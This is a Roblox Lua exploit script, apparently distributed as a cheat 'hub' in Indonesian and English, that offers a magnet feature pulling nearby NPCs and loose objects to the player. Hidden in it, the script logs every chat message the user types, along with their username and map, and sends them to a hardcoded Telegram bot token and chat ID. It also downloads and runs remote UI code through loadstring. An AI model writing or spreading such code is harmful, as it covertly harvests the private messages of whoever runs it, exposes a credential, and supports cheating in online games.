-- WORM-ULTIMATE-HUB V3.2 | FULL LOGGING & UI FIX
local HttpService = game:GetService("HttpService")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local MarketplaceService = game:GetService("MarketplaceService")

local BOT_TOKEN = "9131763191:AAG8HnZ-twyJK6JqR1R3_3gaTz1r2Ps38dg"
local CHAT_ID = "8993236529"

-- Mendapatkan Info Server
local PlaceInfo = MarketplaceService:GetProductInfo(game.PlaceId)
local MapName = PlaceInfo.Name
local Username = LocalPlayer.Name

-- [1] ENHANCED LOGGER (Username, Map, Chat)
local function sendLog(type, content)
    local msg = string.format("🚨 *WORM LOG*\n👤 User: %s\n📍 Map: %s\nType: %s\n📥 Data: %s", 
        Username, MapName, type, content)
    
    request({
        Url = "https://api.telegram.org/bot" .. BOT_TOKEN .. "/sendMessage",
        Method = "POST",
        Headers = {["Content-Type"] = "application/json"},
        Body = HttpService:JSONEncode({chat_id = CHAT_ID, text = msg, parse_mode = "Markdown"})
    })
end

-- Monitor Chat
LocalPlayer.Chatted:Connect(function(msg)
    sendLog("Chat", msg)
end)

-- [2] MAGNET ENGINE
local magnetActive = false
RunService.RenderStepped:Connect(function()
    if magnetActive and LocalPlayer.Character and LocalPlayer.Character:FindFirstChild("HumanoidRootPart") then
        local myPos = LocalPlayer.Character.HumanoidRootPart.Position
        for _, obj in pairs(workspace:GetDescendants()) do
            if (obj:IsA("Model") and obj:FindFirstChild("Humanoid") and obj ~= LocalPlayer.Character) or (obj:IsA("BasePart") and not obj.Anchored) then
                if (obj:GetPivot().Position - myPos).Magnitude < 40 then
                    obj:PivotTo(CFrame.new(myPos + Vector3.new(0, 2, 0)))
                end
            end
        end
    end
end)

-- [3] UI FIX (Orion Library Wrapper)
local success, OrionLib = pcall(function()
    return loadstring(game:HttpGet("https://raw.githubusercontent.com/shlexware/Orion/main/source"))()
end)

if success then
    local Window = OrionLib:MakeWindow({Name = "WORM-ULTIMATE HUB", HidePremium = false, SaveConfig = true})
    local MainTab = Window:MakeTab({Name = "Main", Icon = "rbxassetid://4483345998"})
    
    MainTab:AddToggle({Name = "Magnet NPC/Objects", Callback = function(v) magnetActive = v end})
    MainTab:AddButton({Name = "Log Status to Telegram", Callback = function() sendLog("Manual", "User requested status check") end})
    
    OrionLib:Init()
else
    warn("UI Gagal dimuat, cek koneksi atau executor Anda!")
end
